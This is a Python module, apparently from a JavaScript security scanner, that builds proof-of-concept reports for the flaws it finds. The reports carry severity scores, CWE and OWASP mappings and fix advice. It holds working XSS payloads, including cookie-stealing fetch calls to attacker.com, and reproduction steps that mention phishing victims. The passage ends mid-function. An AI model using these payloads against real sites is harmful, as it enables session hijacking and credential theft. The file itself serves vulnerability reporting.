"""
Enhanced POC Generator with markdown reproduction guides.
Generates step-by-step exploit documentation for each vulnerability.
"""

import logging
from typing import Dict, Any, List, Optional
from pathlib import Path
from datetime import datetime
from dataclasses import dataclass
import re

from jsanalyzer.core.finding import Finding, VulnerabilityType, Severity

logger = logging.getLogger(__name__)


@dataclass
class ExploitModel:
    """Structured exploit model derived from finding analysis."""
    source: str
    sink: str
    context: str  # html, script, url, json, attribute
    injection_point: str
    requires_encoding: bool
    transformation_chain: List[str]
    trust_level: Optional[str] = None
    bypass_sanitizer: bool = False


class PayloadContextBuilder:
    """Builds context-aware payloads based on sink and context."""
    
    # Sink to context mapping
    SINK_CONTEXTS = {
        'innerHTML': 'html',
        'outerHTML': 'html',
        'insertAdjacentHTML': 'html',
        'document.write': 'html',
        'document.writeln': 'html',
        'eval': 'script',
        'Function': 'script',
        'setTimeout': 'script',
        'setInterval': 'script',
        'location': 'url',
        'location.href': 'url',
        'location.replace': 'url',
        'window.open': 'url',
        'setAttribute': 'attribute',
        'textContent': 'text',
        'innerText': 'text',
    }
    
    # Context-specific payloads
    PAYLOADS = {
        'html': {
            'basic': '<img src=x onerror="alert(document.domain)">',
            'encoded': '&lt;img src=x onerror=&quot;alert(1)&quot;&gt;',
            'bypass': '<svg/onload=alert(document.domain)>',
            'exfil': '<img src=x onerror="fetch(\'https://attacker.com/?c=\'+document.cookie)">',
        },
        'script': {
            'basic': 'alert(document.domain)',
            'exfil': 'fetch("https://attacker.com/?c="+document.cookie)',
            'bypass': 'window["eval"]("alert(1)")',
        },
        'url': {
            'basic': 'javascript:alert(document.domain)',
            'data_uri': 'data:text/html,<script>alert(1)</script>',
            'bypass': 'javascript:window.onerror=alert;throw%201',
        },
        'attribute': {
            'basic': '" onload="alert(document.domain)',
            'bypass': '" autofocus onfocus="alert(1)',
        },
        'text': {
            'basic': 'No XSS - safe sink (textContent)',
        },
    }
    
    @classmethod
    def get_context(cls, sink: str) -> str:
        """Determine context from sink."""
        sink_lower = sink.lower()
        for pattern, context in cls.SINK_CONTEXTS.items():
            if pattern.lower() in sink_lower:
                return context
        return 'html'  # default
    
    @classmethod
    def build_payload(cls, model: ExploitModel) -> str:
        """Build context-aware payload from exploit model."""
        context_payloads = cls.PAYLOADS.get(model.context, cls.PAYLOADS['html'])
        
        # Use bypass payload if sanitizer detected
        if model.bypass_sanitizer and 'bypass' in context_payloads:
            base_payload = context_payloads['bypass']
        else:
            base_payload = context_payloads['basic']
        
        # Apply encoding if required
        if model.requires_encoding:
            if model.context == 'url':
                import urllib.parse
                base_payload = urllib.parse.quote(base_payload)
        
        return base_payload
    
    @classmethod
    def build_injection_url(cls, url: str, injection_point: str, payload: str) -> str:
        """Build final exploit URL with payload."""
        if injection_point == "location.hash":
            return f"{url}#{payload}"
        elif injection_point == "location.search" or "?" in injection_point:
            param = injection_point.split('?')[-1].split('=')[0] if '=' in injection_point else 'q'
            sep = '&' if '?' in url else '?'
            return f"{url}{sep}{param}={payload}"
        else:
            # Generic parameter
            sep = '&' if '?' in url else '?'
            return f"{url}{sep}{injection_point}={payload}"


class RedirectParameterExtractor:
    """Extracts redirect parameters from findings."""
    
    # Common redirect parameter patterns
    REDIRECT_PARAMS = [
        'redirect', 'redirect_uri', 'redirect_url',
        'next', 'continue', 'return', 'returnUrl', 'return_url',
        'url', 'dest', 'destination', 'goto', 'target',
        'callback', 'callbackUrl', 'callback_url',
        'to', 'forward', 'redir',
    ]
    
    @classmethod
    def extract_param(cls, finding: Finding) -> str:
        """Extract redirect parameter from finding metadata or code."""
        # Check metadata first
        if 'redirect_param' in finding.metadata:
            return finding.metadata['redirect_param']
        
        # Try to extract from code snippet
        if finding.location and finding.location.code_snippet:
            code = finding.location.code_snippet
            for param in cls.REDIRECT_PARAMS:
                # Look for patterns like: getParam('redirect'), params.next, etc.
                if re.search(rf"['\"]({param})['\"]|\b{param}\s*[:=]", code, re.IGNORECASE):
                    return param
        
        # Default fallback
        return 'redirect'


# CVSS 3.1 Base Scores by vulnerability type
CVSS_SCORES: Dict[VulnerabilityType, Dict[str, Any]] = {
    VulnerabilityType.DOM_XSS: {
        "score": 6.1,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
        "severity": "Medium"
    },
    VulnerabilityType.REFLECTED_XSS: {
        "score": 6.1,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
        "severity": "Medium"
    },
    VulnerabilityType.STORED_XSS: {
        "score": 7.2,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:N",
        "severity": "High"
    },
    VulnerabilityType.HARDCODED_SECRET: {
        "score": 7.5,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
        "severity": "High"
    },
    VulnerabilityType.PROTOTYPE_POLLUTION: {
        "score": 7.3,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:L/A:L",
        "severity": "High"
    },
    VulnerabilityType.OPEN_REDIRECT: {
        "score": 4.7,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:N/I:L/A:N",
        "severity": "Medium"
    },
    VulnerabilityType.SSRF: {
        "score": 7.5,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
        "severity": "High"
    },
    VulnerabilityType.INSECURE_POSTMESSAGE: {
        "score": 6.1,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N",
        "severity": "Medium"
    },
    VulnerabilityType.CORS_MISCONFIGURATION: {
        "score": 5.3,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
        "severity": "Medium"
    },
    VulnerabilityType.TEMPLATE_INJECTION: {
        "score": 8.6,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N",
        "severity": "High"
    },
    VulnerabilityType.CSRF: {
        "score": 6.5,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N",
        "severity": "Medium"
    },
    VulnerabilityType.IDOR: {
        "score": 7.5,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N",
        "severity": "High"
    },
    VulnerabilityType.JWT_VULNERABILITY: {
        "score": 8.1,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N",
        "severity": "High"
    },
    VulnerabilityType.GRAPHQL_ISSUE: {
        "score": 5.3,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
        "severity": "Medium"
    },
    VulnerabilityType.RACE_CONDITION: {
        "score": 7.4,
        "vector": "CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N",
        "severity": "High"
    },
    VulnerabilityType.AUTH_BYPASS: {
        "score": 9.1,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N",
        "severity": "Critical"
    },
    VulnerabilityType.WEAK_CRYPTO: {
        "score": 5.9,
        "vector": "CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:N/A:N",
        "severity": "Medium"
    },
    VulnerabilityType.REDOS: {
        "score": 5.3,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:L",
        "severity": "Medium"
    },
    VulnerabilityType.INFO_DISCLOSURE: {
        "score": 5.3,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
        "severity": "Medium"
    },
    VulnerabilityType.SENSITIVE_DATA_EXPOSURE: {
        "score": 6.5,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
        "severity": "Medium"
    },
    VulnerabilityType.WEBSOCKET_ISSUE: {
        "score": 5.3,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
        "severity": "Medium"
    },
    VulnerabilityType.SRI_MISSING: {
        "score": 3.7,
        "vector": "CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:N/I:L/A:N",
        "severity": "Low"
    },
    VulnerabilityType.TABNABBING: {
        "score": 4.3,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:L/A:N",
        "severity": "Medium"
    },
    VulnerabilityType.CLICKJACKING: {
        "score": 4.3,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:L/A:N",
        "severity": "Medium"
    },
    VulnerabilityType.PATH_TRAVERSAL: {
        "score": 7.5,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N",
        "severity": "High"
    },
    VulnerabilityType.COMMAND_INJECTION: {
        "score": 9.8,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H",
        "severity": "Critical"
    },
    VulnerabilityType.INSECURE_STORAGE: {
        "score": 5.3,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
        "severity": "Medium"
    },
    VulnerabilityType.DEPENDENCY_CONFUSION: {
        "score": 8.3,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L",
        "severity": "High"
    },
    VulnerabilityType.SUBDOMAIN_TAKEOVER: {
        "score": 7.5,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N",
        "severity": "High"
    },
    VulnerabilityType.OTHER: {
        "score": 5.0,
        "vector": "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N",
        "severity": "Medium"
    }
}

# CWE IDs by vulnerability type
CWE_MAPPING: Dict[VulnerabilityType, Dict[str, Any]] = {
    VulnerabilityType.DOM_XSS: {
        "id": "CWE-79",
        "name": "Improper Neutralization of Input During Web Page Generation",
        "url": "https://cwe.mitre.org/data/definitions/79.html"
    },
    VulnerabilityType.REFLECTED_XSS: {
        "id": "CWE-79",
        "name": "Improper Neutralization of Input During Web Page Generation",
        "url": "https://cwe.mitre.org/data/definitions/79.html"
    },
    VulnerabilityType.STORED_XSS: {
        "id": "CWE-79",
        "name": "Improper Neutralization of Input During Web Page Generation",
        "url": "https://cwe.mitre.org/data/definitions/79.html"
    },
    VulnerabilityType.HARDCODED_SECRET: {
        "id": "CWE-798",
        "name": "Use of Hard-coded Credentials",
        "url": "https://cwe.mitre.org/data/definitions/798.html"
    },
    VulnerabilityType.PROTOTYPE_POLLUTION: {
        "id": "CWE-1321",
        "name": "Improperly Controlled Modification of Object Prototype Attributes",
        "url": "https://cwe.mitre.org/data/definitions/1321.html"
    },
    VulnerabilityType.OPEN_REDIRECT: {
        "id": "CWE-601",
        "name": "URL Redirection to Untrusted Site",
        "url": "https://cwe.mitre.org/data/definitions/601.html"
    },
    VulnerabilityType.SSRF: {
        "id": "CWE-918",
        "name": "Server-Side Request Forgery",
        "url": "https://cwe.mitre.org/data/definitions/918.html"
    },
    VulnerabilityType.INSECURE_POSTMESSAGE: {
        "id": "CWE-346",
        "name": "Origin Validation Error",
        "url": "https://cwe.mitre.org/data/definitions/346.html"
    },
    VulnerabilityType.CORS_MISCONFIGURATION: {
        "id": "CWE-942",
        "name": "Permissive Cross-domain Policy with Untrusted Domains",
        "url": "https://cwe.mitre.org/data/definitions/942.html"
    },
    VulnerabilityType.TEMPLATE_INJECTION: {
        "id": "CWE-94",
        "name": "Improper Control of Generation of Code",
        "url": "https://cwe.mitre.org/data/definitions/94.html"
    },
    VulnerabilityType.CSRF: {
        "id": "CWE-352",
        "name": "Cross-Site Request Forgery",
        "url": "https://cwe.mitre.org/data/definitions/352.html"
    },
    VulnerabilityType.IDOR: {
        "id": "CWE-639",
        "name": "Authorization Bypass Through User-Controlled Key",
        "url": "https://cwe.mitre.org/data/definitions/639.html"
    },
    VulnerabilityType.JWT_VULNERABILITY: {
        "id": "CWE-347",
        "name": "Improper Verification of Cryptographic Signature",
        "url": "https://cwe.mitre.org/data/definitions/347.html"
    },
    VulnerabilityType.GRAPHQL_ISSUE: {
        "id": "CWE-200",
        "name": "Exposure of Sensitive Information to an Unauthorized Actor",
        "url": "https://cwe.mitre.org/data/definitions/200.html"
    },
    VulnerabilityType.RACE_CONDITION: {
        "id": "CWE-362",
        "name": "Concurrent Execution with Shared Resource with Improper Synchronization",
        "url": "https://cwe.mitre.org/data/definitions/362.html"
    },
    VulnerabilityType.AUTH_BYPASS: {
        "id": "CWE-287",
        "name": "Improper Authentication",
        "url": "https://cwe.mitre.org/data/definitions/287.html"
    },
    VulnerabilityType.WEAK_CRYPTO: {
        "id": "CWE-327",
        "name": "Use of a Broken or Risky Cryptographic Algorithm",
        "url": "https://cwe.mitre.org/data/definitions/327.html"
    },
    VulnerabilityType.REDOS: {
        "id": "CWE-1333",
        "name": "Inefficient Regular Expression Complexity",
        "url": "https://cwe.mitre.org/data/definitions/1333.html"
    },
    VulnerabilityType.INFO_DISCLOSURE: {
        "id": "CWE-200",
        "name": "Exposure of Sensitive Information to an Unauthorized Actor",
        "url": "https://cwe.mitre.org/data/definitions/200.html"
    },
    VulnerabilityType.SENSITIVE_DATA_EXPOSURE: {
        "id": "CWE-311",
        "name": "Missing Encryption of Sensitive Data",
        "url": "https://cwe.mitre.org/data/definitions/311.html"
    },
    VulnerabilityType.WEBSOCKET_ISSUE: {
        "id": "CWE-1385",
        "name": "Missing Origin Validation in WebSockets",
        "url": "https://cwe.mitre.org/data/definitions/1385.html"
    },
    VulnerabilityType.SRI_MISSING: {
        "id": "CWE-353",
        "name": "Missing Support for Integrity Check",
        "url": "https://cwe.mitre.org/data/definitions/353.html"
    },
    VulnerabilityType.TABNABBING: {
        "id": "CWE-1022",
        "name": "Use of Web Link to Untrusted Target with window.opener Access",
        "url": "https://cwe.mitre.org/data/definitions/1022.html"
    },
    VulnerabilityType.CLICKJACKING: {
        "id": "CWE-1021",
        "name": "Improper Restriction of Rendered UI Layers or Frames",
        "url": "https://cwe.mitre.org/data/definitions/1021.html"
    },
    VulnerabilityType.PATH_TRAVERSAL: {
        "id": "CWE-22",
        "name": "Improper Limitation of a Pathname to a Restricted Directory",
        "url": "https://cwe.mitre.org/data/definitions/22.html"
    },
    VulnerabilityType.COMMAND_INJECTION: {
        "id": "CWE-78",
        "name": "OS Command Injection",
        "url": "https://cwe.mitre.org/data/definitions/78.html"
    },
    VulnerabilityType.INSECURE_STORAGE: {
        "id": "CWE-922",
        "name": "Insecure Storage of Sensitive Information",
        "url": "https://cwe.mitre.org/data/definitions/922.html"
    },
    VulnerabilityType.DEPENDENCY_CONFUSION: {
        "id": "CWE-427",
        "name": "Uncontrolled Search Path Element",
        "url": "https://cwe.mitre.org/data/definitions/427.html"
    },
    VulnerabilityType.SUBDOMAIN_TAKEOVER: {
        "id": "CWE-284",
        "name": "Improper Access Control",
        "url": "https://cwe.mitre.org/data/definitions/284.html"
    },
    VulnerabilityType.OTHER: {
        "id": "CWE-1035",
        "name": "OWASP Top Ten 2017 Category",
        "url": "https://cwe.mitre.org/data/definitions/1035.html"
    }
}

# OWASP Top 10 2021 Mapping
OWASP_MAPPING: Dict[VulnerabilityType, Dict[str, str]] = {
    VulnerabilityType.DOM_XSS: {
        "category": "A03:2021",
        "name": "Injection",
        "url": "https://owasp.org/Top10/A03_2021-Injection/"
    },
    VulnerabilityType.REFLECTED_XSS: {
        "category": "A03:2021",
        "name": "Injection",
        "url": "https://owasp.org/Top10/A03_2021-Injection/"
    },
    VulnerabilityType.STORED_XSS: {
        "category": "A03:2021",
        "name": "Injection",
        "url": "https://owasp.org/Top10/A03_2021-Injection/"
    },
    VulnerabilityType.HARDCODED_SECRET: {
        "category": "A07:2021",
        "name": "Identification and Authentication Failures",
        "url": "https://owasp.org/Top10/A07_2021-Identification_and_Authentication_Failures/"
    },
    VulnerabilityType.PROTOTYPE_POLLUTION: {
        "category": "A03:2021",
        "name": "Injection",
        "url": "https://owasp.org/Top10/A03_2021-Injection/"
    },
    VulnerabilityType.OPEN_REDIRECT: {
        "category": "A01:2021",
        "name": "Broken Access Control",
        "url": "https://owasp.org/Top10/A01_2021-Broken_Access_Control/"
    },
    VulnerabilityType.SSRF: {
        "category": "A10:2021",
        "name": "Server-Side Request Forgery",
        "url": "https://owasp.org/Top10/A10_2021-Server-Side_Request_Forgery/"
    },
    VulnerabilityType.INSECURE_POSTMESSAGE: {
        "category": "A01:2021",
        "name": "Broken Access Control",
        "url": "https://owasp.org/Top10/A01_2021-Broken_Access_Control/"
    },
    VulnerabilityType.CORS_MISCONFIGURATION: {
        "category": "A05:2021",
        "name": "Security Misconfiguration",
        "url": "https://owasp.org/Top10/A05_2021-Security_Misconfiguration/"
    },
    VulnerabilityType.TEMPLATE_INJECTION: {
        "category": "A03:2021",
        "name": "Injection",
        "url": "https://owasp.org/Top10/A03_2021-Injection/"
    },
    VulnerabilityType.CSRF: {
        "category": "A01:2021",
        "name": "Broken Access Control",
        "url": "https://owasp.org/Top10/A01_2021-Broken_Access_Control/"
    },
    VulnerabilityType.IDOR: {
        "category": "A01:2021",
        "name": "Broken Access Control",
        "url": "https://owasp.org/Top10/A01_2021-Broken_Access_Control/"
    },
    VulnerabilityType.JWT_VULNERABILITY: {
        "category": "A02:2021",
        "name": "Cryptographic Failures",
        "url": "https://owasp.org/Top10/A02_2021-Cryptographic_Failures/"
    },
    VulnerabilityType.GRAPHQL_ISSUE: {
        "category": "A01:2021",
        "name": "Broken Access Control",
        "url": "https://owasp.org/Top10/A01_2021-Broken_Access_Control/"
    },
    VulnerabilityType.RACE_CONDITION: {
        "category": "A04:2021",
        "name": "Insecure Design",
        "url": "https://owasp.org/Top10/A04_2021-Insecure_Design/"
    },
    VulnerabilityType.AUTH_BYPASS: {
        "category": "A07:2021",
        "name": "Identification and Authentication Failures",
        "url": "https://owasp.org/Top10/A07_2021-Identification_and_Authentication_Failures/"
    },
    VulnerabilityType.WEAK_CRYPTO: {
        "category": "A02:2021",
        "name": "Cryptographic Failures",
        "url": "https://owasp.org/Top10/A02_2021-Cryptographic_Failures/"
    },
    VulnerabilityType.REDOS: {
        "category": "A03:2021",
        "name": "Injection",
        "url": "https://owasp.org/Top10/A03_2021-Injection/"
    },
    VulnerabilityType.INFO_DISCLOSURE: {
        "category": "A01:2021",
        "name": "Broken Access Control",
        "url": "https://owasp.org/Top10/A01_2021-Broken_Access_Control/"
    },
    VulnerabilityType.SENSITIVE_DATA_EXPOSURE: {
        "category": "A02:2021",
        "name": "Cryptographic Failures",
        "url": "https://owasp.org/Top10/A02_2021-Cryptographic_Failures/"
    },
    VulnerabilityType.WEBSOCKET_ISSUE: {
        "category": "A05:2021",
        "name": "Security Misconfiguration",
        "url": "https://owasp.org/Top10/A05_2021-Security_Misconfiguration/"
    },
    VulnerabilityType.SRI_MISSING: {
        "category": "A05:2021",
        "name": "Security Misconfiguration",
        "url": "https://owasp.org/Top10/A05_2021-Security_Misconfiguration/"
    },
    VulnerabilityType.TABNABBING: {
        "category": "A05:2021",
        "name": "Security Misconfiguration",
        "url": "https://owasp.org/Top10/A05_2021-Security_Misconfiguration/"
    },
    VulnerabilityType.CLICKJACKING: {
        "category": "A05:2021",
        "name": "Security Misconfiguration",
        "url": "https://owasp.org/Top10/A05_2021-Security_Misconfiguration/"
    },
    VulnerabilityType.PATH_TRAVERSAL: {
        "category": "A01:2021",
        "name": "Broken Access Control",
        "url": "https://owasp.org/Top10/A01_2021-Broken_Access_Control/"
    },
    VulnerabilityType.COMMAND_INJECTION: {
        "category": "A03:2021",
        "name": "Injection",
        "url": "https://owasp.org/Top10/A03_2021-Injection/"
    },
    VulnerabilityType.INSECURE_STORAGE: {
        "category": "A04:2021",
        "name": "Insecure Design",
        "url": "https://owasp.org/Top10/A04_2021-Insecure_Design/"
    },
    VulnerabilityType.DEPENDENCY_CONFUSION: {
        "category": "A06:2021",
        "name": "Vulnerable and Outdated Components",
        "url": "https://owasp.org/Top10/A06_2021-Vulnerable_and_Outdated_Components/"
    },
    VulnerabilityType.SUBDOMAIN_TAKEOVER: {
        "category": "A05:2021",
        "name": "Security Misconfiguration",
        "url": "https://owasp.org/Top10/A05_2021-Security_Misconfiguration/"
    },
    VulnerabilityType.OTHER: {
        "category": "A00:2021",
        "name": "Other",
        "url": "https://owasp.org/Top10/"
    }
}


class POCGenerator:
    def _extract_property_name(self, payload: str) -> str:
        """Extract property name from payload for pollution verification step."""
        if '"' in payload:
            try:
                return payload.split('"')[3]
            except IndexError:
                return 'polluted'
        return 'polluted'
    """
    Enhanced Proof-of-Concept generator.
    
    Generates:
    - Markdown reproduction guides
    - Working exploit payloads
    - CVSS 3.1 scores
    - CWE IDs
    - OWASP Top 10 mapping
    """
    
    def __init__(self, output_dir: Optional[Path] = None):
        self.output_dir = output_dir or Path("./poc_reports")
        self.output_dir.mkdir(parents=True, exist_ok=True)
    
    def generate(self, finding: Finding) -> Dict[str, Any]:
        """
        Generate POC for a finding and save as markdown.
        
        Args:
            finding: Validated finding
        
        Returns:
            POC data including payload, steps, CVSS, CWE, OWASP
        """
        vuln_type = finding.vulnerability_type
        
        # Get security metadata
        cvss = CVSS_SCORES.get(vuln_type, CVSS_SCORES[VulnerabilityType.OTHER])
        cwe = CWE_MAPPING.get(vuln_type, CWE_MAPPING[VulnerabilityType.OTHER])
        owasp = OWASP_MAPPING.get(vuln_type, OWASP_MAPPING[VulnerabilityType.OTHER])
        
        # Generate exploit payload and steps
        poc = self._generate_exploit(finding)
        # Always save markdown POC file
        self.save_markdown(finding)
        
        return {
            "poc_code": poc["payload"],
            "steps": poc["steps"],
            "prerequisites": poc["prerequisites"],
            "impact": poc["impact"],
            "remediation": poc["remediation"],
            "cvss": cvss,
            "cwe": cwe,
            "owasp": owasp,
        }
    
    def generate_markdown(self, finding: Finding) -> str:
        """
        Generate markdown reproduction guide.
        
        Args:
            finding: Validated finding
        
        Returns:
            Markdown content
        """
        vuln_type = finding.vulnerability_type
        cvss = CVSS_SCORES.get(vuln_type, CVSS_SCORES[VulnerabilityType.OTHER])
        cwe = CWE_MAPPING.get(vuln_type, CWE_MAPPING[VulnerabilityType.OTHER])
        owasp = OWASP_MAPPING.get(vuln_type, OWASP_MAPPING[VulnerabilityType.OTHER])
        exploit = self._generate_exploit(finding)
        poc = {
            "poc_code": exploit["payload"],
            "steps": exploit["steps"],
            "prerequisites": exploit["prerequisites"],
            "impact": exploit["impact"],
            "remediation": exploit["remediation"],
            "cvss": cvss,
            "cwe": cwe,
            "owasp": owasp,
        }
        
        md = f"""# Vulnerability Report: {finding.title}

## Summary
| Property | Value |
|----------|-------|
| **ID** | `{finding.id[:12]}` |
| **Type** | {finding.vulnerability_type.value} |
| **Severity** | {finding.severity.value.upper()} |
| **Confidence** | {finding.confidence}% |
| **Source URL** | {finding.source_url or 'N/A'} |

---

## Security Classification

### CVSS 3.1
- **Score**: {poc['cvss']['score']} ({poc['cvss']['severity']})
- **Vector**: `{poc['cvss']['vector']}`

### CWE
- **ID**: [{poc['cwe']['id']}]({poc['cwe']['url']})
- **Name**: {poc['cwe']['name']}

### OWASP Top 10 (2021)
- **Category**: {poc['owasp']['category']}
- **Name**: [{poc['owasp']['name']}]({poc['owasp']['url']})

---

## Description
{finding.description}

---

## Vulnerable Code
```javascript
{finding.location.code_snippet if finding.location else 'N/A'}
```

**Location**: {finding.location.file_path if finding.location else 'N/A'}
**Line**: {finding.location.line_start if finding.location else 'N/A'}

---

## Proof of Concept

### Prerequisites
{self._format_list(poc['prerequisites'])}

### Exploit Payload
```
{poc['poc_code']}
```

### Reproduction Steps
{self._format_numbered_list(poc['steps'])}

---

## Impact
{poc['impact']}

---

## Remediation
{poc['remediation']}

---

*Generated by JSAnalyzer on {datetime.now():%Y-%m-%d %H:%M:%S}*
"""
        return md
    
    def save_markdown(self, finding: Finding) -> Path:
        """Save markdown POC to file."""
        md = self.generate_markdown(finding)
        filename = f"POC_{finding.id[:8]}_{finding.vulnerability_type.value}.md"
        filepath = self.output_dir / filename
        
        with open(filepath, 'w', encoding='utf-8') as f:
            f.write(md)
        
        logger.info(f"POC saved: {filepath}")
        return filepath
    
    def generate_all(self, findings: List[Finding]) -> List[Path]:
        """Generate markdown POCs for all findings."""
        paths = []
        for finding in findings:
            path = self.save_markdown(finding)
            paths.append(path)
        return paths
    
    def _generate_exploit(self, finding: Finding) -> Dict[str, Any]:
        """Generate exploit details based on vulnerability type."""
        vuln_type = finding.vulnerability_type
        url = finding.source_url or "https://target.com"
        
        generators = {
            VulnerabilityType.DOM_XSS: self._gen_dom_xss,
            VulnerabilityType.HARDCODED_SECRET: self._gen_secret,
            VulnerabilityType.PROTOTYPE_POLLUTION: self._gen_prototype,
            VulnerabilityType.OPEN_REDIRECT: self._gen_redirect,
            VulnerabilityType.SSRF: self._gen_ssrf,
            VulnerabilityType.INSECURE_POSTMESSAGE: self._gen_postmessage,
        }
        
        # Route postmessage findings that arrive as DOM_XSS (detector uses DOM_XSS type)
        if vuln_type == VulnerabilityType.DOM_XSS:
            subtype = (finding.metadata or {}).get('vuln_subtype', '')
            if subtype == 'postmessage':
                return self._gen_postmessage(finding, url)
        
        gen_func = generators.get(vuln_type, self._gen_generic)
        return gen_func(finding, url)
    
    def _gen_dom_xss(self, finding: Finding, url: str) -> Dict[str, Any]:
        """Generate context-aware DOM XSS PoC derived from analysis."""
        # Extract from finding metadata (populated by symbolic executor)
        source = finding.metadata.get("source", "location.hash")
        sink = finding.metadata.get("sink", "innerHTML")
        transformations = finding.metadata.get("transformations", [])
        trust_level = finding.metadata.get("trust_level", "UNKNOWN")
        
        # Build structured exploit model
        context = PayloadContextBuilder.get_context(sink)
        model = ExploitModel(
            source=source,
            sink=sink,
            context=context,
            injection_point=source,
            requires_encoding='url' in source.lower() or 'search' in source.lower(),
            transformation_chain=transformations,
            trust_level=trust_level,
            bypass_sanitizer='sanitize' in ' '.join(transformations).lower()
        )
        
        # Generate context-aware payload
        base_payload = PayloadContextBuilder.build_payload(model)
        exploit_url = PayloadContextBuilder.build_injection_url(url, source, base_payload)
        
        # Build context-specific steps
        steps = []
        if context == 'html':
            steps = [
                f"1. Open browser and navigate to: {url}",
                f"2. Inject payload into `{source}` parameter",
                f"3. Payload flows to `{sink}` sink (context: HTML)",
                "4. Observe alert execution",
                "5. Replace with exfil payload for cookie theft"
            ]
        elif context == 'script':
            steps = [
                f"1. Navigate to: {url}",
                f"2. Inject JavaScript payload into `{source}`",
                f"3. Payload executed directly by `{sink}` (script context)",
                "4. For RCE-style impact, use: `fetch('/admin/delete')`"
            ]
        elif context == 'url':
            steps = [
                f"1. Craft URL with payload in `{source}`",
                f"2. Send to victim (phishing)",
                f"3. Payload parsed by `{sink}` as URL",
                "4. JavaScript executes via javascript: protocol or data: URI"
            ]
        else:
            steps = [
                f"1. Inject payload into `{source}` parameter",
                f"2. Data flows through: {' → '.join(transformations) if transformations else 'direct flow'}",
                f"3. Reaches sink: `{sink}`",
                "4. Observe execution"
            ]
        
        # Check CSP from metadata
        csp_present = finding.metadata.get("csp_present", False)
        csp_policy = finding.metadata.get("csp_policy", "")
        
        prerequisites = [
            "Browser with JavaScript enabled",
            f"Tainted data flow: `{source}` → `{sink}`",
            f"Trust level: {trust_level}"
        ]
        
        if csp_present:
            prerequisites.append(f"⚠️ CSP detected: {csp_policy} - may block execution")
            prerequisites.append("Consider CSP bypass techniques or report as defense-in-depth")
        else:
            prerequisites.append("✓ No CSP detected")
        
        return {
            "payload": exploit_url,
            "payload_only": base_payload,
            "exploit_model": {
                "source": model.source,
                "sink": model.sink,
                "context": model.context,
                "injection_point": model.injection_point,
                "requires_encoding": model.requires_encoding,
                "transformation_chain": model.transformation_chain,
            },
            "steps": steps,
            "prerequisites": prerequisites,
            "impact": f"An attacker can execute arbitrary JavaScript in the victim's browser via {sink} sink. Context: {context}. Impact: session hijacking, credential theft, CSRF, defacement.",
            "remediation": f"""1. **Context-aware output encoding**: {context.upper()} context requires proper escaping
2. **Replace dangerous sink**: `{sink}` → `textContent` (safe) or DOMPurify.sanitize() (HTML)
3. **Implement CSP**: `Content-Security-Policy: default-src 'self'; script-src 'self'` (blocks inline)
4. **Input validation**: Whitelist expected values for `{source}`
5. **Avoid eval-like sinks**: Never use eval(), Function(), setTimeout(string) with user input"""
        }
    
    def _gen_secret(self, finding: Finding, url: str) -> Dict[str, Any]:
        """Generate hardcoded secret PoC - separates evidence from manual verification."""
        key_name = finding.metadata.get("key_name", "apiKey")
        raw_value = finding.metadata.get("secret_value", finding.metadata.get("masked_value", "****"))
        secret_type = finding.metadata.get("secret_type", "API Key")
        line_number = finding.location.line_start if finding.location else 0
        
        # PoC = Proof that secret exists (not manual recon)
        evidence = {
            "file": url,
            "line": line_number,
            "variable": key_name,
            "value": raw_value,  # Full unmasked value for searching
            "type": secret_type,
        }
        
        # This is the PROOF (not manual steps)
        proof_snippet = finding.location.code_snippet if finding.location else f"const {key_name} = '{raw_value}'"
        
        return {
            "payload": proof_snippet,  # Actual code evidence
            "evidence": evidence,
            "proof_type": "static_analysis",  # Not curl, not grep
            "steps": [
                "**Proof of Exposure:**",
                f"  - File: {url}",
                f"  - Line: {line_number}",
                f"  - Variable: `{key_name}`",
                f"  - Type: {secret_type}",
                f"  - Value: `{raw_value}` (full value for searching in codebase)",
            ],
            "manual_verification": [
                "**Manual Verification Steps (if needed):**",
